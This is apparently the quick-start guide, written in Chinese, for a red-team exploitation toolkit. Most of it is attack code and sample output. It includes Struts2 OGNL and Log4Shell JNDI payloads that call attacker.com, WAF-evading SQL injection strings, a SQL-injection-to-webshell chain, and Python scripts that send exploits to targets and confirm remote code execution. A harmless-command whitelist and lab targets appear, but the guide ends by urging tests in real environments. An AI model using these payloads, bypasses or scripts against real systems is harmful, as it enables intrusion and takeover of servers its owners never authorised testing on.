# 🚀 Red Team - 快速开始指南

## 📋 目录
1. [环境准备](#环境准备)
2. [基础测试](#基础测试)
3. [实战示例](#实战示例)
4. [集成使用](#集成使用)
5. [常见问题](#常见问题)

---

## 环境准备

### 1. 安装依赖
```bash
cd backend
pip install -r requirements.txt
```

### 2. 验证安装
```bash
python -c "from exploit_engine import ExploitEngine; print('✅ Exploit Engine OK')"
python -c "from callback_server import CallbackServer; print('✅ Callback Server OK')"
python -c "from waf_bypass import WAFBypass; print('✅ WAF Bypass OK')"
```

---

## 基础测试

### Test 1: Payload Generators

#### RCE Payloads
```bash
python payload_generators/rce_generator.py
```

**输出示例:**
```
=== Java RCE Payloads (Struts2) ===
1. %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...
2. ${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...
3. %{(#request.map=#@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...

=== PHP RCE Payloads ===
1. system('whoami');
2. echo exec('whoami');
3. echo shell_exec('whoami');
...
```

#### SQL Injection Payloads
```bash
python payload_generators/sqli_generator.py
```

#### Deserialization Payloads
```bash
python payload_generators/deser_generator.py
```

### Test 2: Callback Server

#### 启动服务器
```bash
python callback_server.py
```

**输出:**
```
[Callback Server] Started on http://127.0.0.1:8888
Callback URL: http://127.0.0.1:8888/abc-123-def
Callback ID: abc-123-def
Waiting for callback...
Test: curl http://127.0.0.1:8888/abc-123-def
```

#### 测试回调 (新终端)
```bash
curl http://127.0.0.1:8888/abc-123-def
curl http://127.0.0.1:8888/health
```

### Test 3: Exploit Engine
```bash
python exploit_engine.py
```

**输出示例:**
```
=== Test 1: Struts2 S2-066 ===
Struts2 S2-066 File Upload RCE - Priority: 10
Payloads: 3
First payload: %{(#_='multipart/form-data')...

=== Test 2: Log4j Log4Shell ===
Log4j2 Log4Shell JNDI RCE - Priority: 10
Payloads: 9
  1. ${jndi:ldap://attacker.com:1389/Exploit}
  2. ${jndi:ldap://127.0.0.1:1389/Exploit}
  3. ${jndi:${lower:l}${lower:d}a${lower:p}://attacker.com:1389/Exploit}
```

### Test 4: WAF Bypass
```bash
python waf_bypass.py
```

**输出示例:**
```
=== Test 1: WAF Detection ===
Detected WAF: Cloudflare

=== Test 2: SQL Injection Bypass ===
1. 1'/**/UNION/**/SELECT/**/1,2,3--
2. 1'%20UnIoN%20SeLeCt%201,2,3--
3. 1'/*!50000UNION*/SELECT 1,2,3--
...
```

### Test 5: Attack Chain
```bash
python attack_chain.py
```

**输出示例:**
```
=== Test 3: Visualize Chain ===
╔═══════════════════════════════════════════════════════════╗
║                    SQL注入 → Webshell                      ║
╠═══════════════════════════════════════════════════════════╣
║              通过SQL注入写入webshell                        ║
╚═══════════════════════════════════════════════════════════╝

  ✅ Step 1: SQLI
     └─ SQL注入确认
     │
     ▼
  ✅ Step 2: SQLI_FILE_WRITE
     └─ 使用INTO OUTFILE写入webshell
     │
     ▼
  ✅ Step 3: WEBSHELL_ACCESS
     └─ 访问webshell执行命令

  Progress: 3/3 steps
  Status: ✅ SUCCESS
```

---

## 实战示例

### 示例1: 测试SQL注入 (testphp.vulnweb.com)

```python
import asyncio
import aiohttp
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator

async def test_sqli():
    # 目标URL
    target = 'http://testphp.vulnweb.com/artists.php'
    
    # 生成exploit
    engine = ExploitEngine()
    exploits = engine.generate_exploit('SQLI-GENERIC', {
        'url': target,
        'vuln_type': 'sqli',
        'columns': 3,
        'db_type': 'mysql'
    })
    
    # 测试
    validator = ExploitValidator()
    async with aiohttp.ClientSession() as session:
        for exploit in exploits:
            print(f"Testing: {exploit.name}")
            
            for payload in exploit.payloads[:3]:
                test_url = f"{target}?artist={payload}"
                
                async with session.get(test_url) as resp:
                    response = await resp.text()
                    
                    if validator.validate_sqli(response, 'union'):
                        print(f"✅ VERIFIED! Payload: {payload[:50]}...")
                        return True
    
    return False

# 运行
asyncio.run(test_sqli())
```

### 示例2: 测试Struts2 RCE

```python
import asyncio
import aiohttp
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator

async def test_struts2():
    # 目标URL (需要自己搭建靶场)
    target = 'http://localhost:8080/struts2-showcase/'
    
    # 生成exploit
    engine = ExploitEngine()
    exploits = engine.generate_exploit('CVE-2023-50164', {
        'url': target,
        'framework': 'struts2'
    })
    
    # 测试
    validator = ExploitValidator()
    async with aiohttp.ClientSession() as session:
        for exploit in exploits:
            print(f"Testing: {exploit.name}")
            
            for payload in exploit.payloads:
                headers = {'Content-Type': payload}
                
                async with session.post(target, headers=headers) as resp:
                    response = await resp.text()
                    
                    if validator.validate_rce(response, 'root'):
                        print(f"✅ VERIFIED! Struts2 RCE successful")
                        return True
    
    return False

asyncio.run(test_struts2())
```

### 示例3: 测试Log4j JNDI注入

```python
import asyncio
import aiohttp
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator
from callback_server import CallbackServer

async def test_log4j():
    # 启动回调服务器
    callback = CallbackServer('127.0.0.1', 8888)
    await callback.start()
    
    # 目标URL
    target = 'http://localhost:8080/log4j-app/'
    
    # 生成回调URL
    callback_id, callback_url = callback.generate_unique_url(
        'CVE-2021-44228',
        target
    )
    
    # 生成exploit
    engine = ExploitEngine()
    exploits = engine.generate_exploit('CVE-2021-44228', {
        'url': target,
        'framework': 'log4j',
        'callback_url': callback_url.replace('http://', '')
    })
    
    # 测试
    validator = ExploitValidator(callback)
    async with aiohttp.ClientSession() as session:
        for exploit in exploits:
            for payload in exploit.payloads[:3]:
                headers = {
                    'User-Agent': payload,
                    'X-Api-Version': payload
                }
                
                async with session.get(target, headers=headers) as resp:
                    await resp.text()
                
                # 等待回调
                await asyncio.sleep(3)
                
                if validator.validate_ssrf(callback_id, timeout=2):
                    print(f"✅ VERIFIED! Log4j JNDI successful")
                    await callback.stop()
                    return True
    
    await callback.stop()
    return False

asyncio.run(test_log4j())
```

### 示例4: WAF绕过

```python
from waf_bypass import WAFBypass

# 检测WAF
waf = WAFBypass()
headers = {'Server': 'cloudflare', 'CF-RAY': '12345'}
detected = waf.detect_waf(headers)
print(f"Detected WAF: {detected}")

# 生成绕过payload
original = "1' UNION SELECT 1,2,3--"
bypassed = waf.bypass_sqli_waf(original, detected)

print(f"\n原始payload: {original}")
print(f"\n绕过payload:")
for i, payload in enumerate(bypassed[:10], 1):
    print(f"{i}. {payload}")
```

### 示例5: 构建攻击链

```python
from attack_chain import AttackChainBuilder

# 创建builder
builder = AttackChainBuilder()

# 发现的漏洞
vulnerabilities = [
    {
        'type': 'sqli',
        'severity': 'high',
        'location': '/api/users',
        'payload': "1' UNION SELECT 1,2,3--",
        'cve_id': 'CVE-2023-12345'
    },
    {
        'type': 'file_upload',
        'severity': 'critical',
        'location': '/upload',
        'payload': 'shell.php'
    }
]

# 构建攻击链
chain = builder.build_chain(vulnerabilities)

# 可视化
print(builder.visualize_chain(chain))

# 执行攻击链
result = builder.execute_chain(chain)
print(f"\n执行结果:")
print(f"Success: {result['success']}")
print(f"Completed: {result['completed_steps']}/{result['total_steps']}")
```

---

## 集成使用

### 完整集成测试

```bash
python test_red_team_integration.py
```

**这个脚本会:**
1. 启动Callback Server
2. 测试SQL注入 (testphp.vulnweb.com)
3. 测试Struts2 RCE (如果有靶场)
4. 测试Log4j JNDI (如果有靶场)
5. 生成测试报告

### 集成到Scanner

```python
# 在scanner.py中
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator
from callback_server import get_callback_server

class VulnerabilityScanner:
    def __init__(self):
        self.exploit_engine = ExploitEngine()
        self.validator = ExploitValidator()
        self.callback_server = None
    
    async def scan(self, target):
        # 启动回调服务器
        self.callback_server = await get_callback_server()
        self.validator.callback_server = self.callback_server
        
        # 扫描漏洞...
        vulnerabilities = await self.detect_vulnerabilities(target)
        
        # 自动生成并验证exploit
        for vuln in vulnerabilities:
            if vuln.cve_id:
                exploits = self.exploit_engine.generate_exploit(
                    vuln.cve_id,
                    {'url': target, 'framework': vuln.framework}
                )
                
                for exploit in exploits:
                    # 发送payload
                    response = await self.send_payload(exploit)
                    
                    # 验证
                    verified = self.validator.validate_rce(
                        response,
                        'root'
                    )
                    
                    if verified:
                        vuln.exploit_verified = True
                        vuln.exploits.append(exploit)
```

---

## 常见问题

### Q1: Callback Server启动失败？
**A:** 检查端口8888是否被占用
```bash
# Windows
netstat -ano | findstr :8888

# Linux/Mac
lsof -i :8888
```

### Q2: Payload生成失败？
**A:** 确保命令在无害命令白名单中
```python
HARMLESS_COMMANDS = [
    'whoami', 'pwd', 'hostname', 'id', 'echo',
    'uname', 'cat /etc/hostname', 'cat /etc/issue'
]
```

### Q3: 验证总是失败？
**A:** 检查响应内容和预期输出
```python
# 打印响应内容
print(f"Response: {response[:500]}")

# 检查验证逻辑
validator.validate_rce(response, 'root')  # 检查是否包含'root'
```

### Q4: WAF绕过不生效？
**A:** 尝试更多绕过方式
```python
# 生成所有绕过payload
bypassed = waf.bypass_sqli_waf(original, waf_type)

# 逐个测试
for payload in bypassed:
    # 测试...
    pass
```

### Q5: 如何添加新的CVE？
**A:** 在exploit_engine.py中添加
```python
elif cve_id == 'CVE-2024-12345':
    payloads = self.rce_gen.generate_java_rce('whoami', 'framework')
    exploits.append(Exploit(
        cve_id='CVE-2024-12345',
        name='New Vulnerability',
        type='rce',
        severity='critical',
        payloads=payloads,
        target_framework='framework',
        priority=10
    ))
```

---

## 🎯 测试清单

- [ ] ✅ Payload Generators测试通过
- [ ] ✅ Callback Server启动成功
- [ ] ✅ Exploit Engine生成exploit
- [ ] ✅ Exploit Validator验证成功
- [ ] ✅ WAF Bypass生成绕过payload
- [ ] ✅ Attack Chain构建成功
- [ ] ✅ 集成测试运行成功
- [ ] ⏳ 真实靶场测试 (testphp.vulnweb.com)
- [ ] ⏳ Scanner集成完成

---

## 📚 相关文档

- [RED_TEAM_FINAL_STATUS.md](RED_TEAM_FINAL_STATUS.md) - 完整状态报告
- [RED_TEAM_COMPLETE.md](RED_TEAM_COMPLETE.md) - 已完成功能
- [IMPLEMENTATION_STATUS.md](IMPLEMENTATION_STATUS.md) - 实现状态

---

## 🔥 下一步

1. **运行所有测试** - 确保所有组件正常工作
2. **测试真实靶场** - testphp.vulnweb.com
3. **完成Scanner集成** - 让扫描器自动使用exploit
4. **实战测试** - 在真实环境中验证

**准备好了吗？开始实战！** 💪🔥

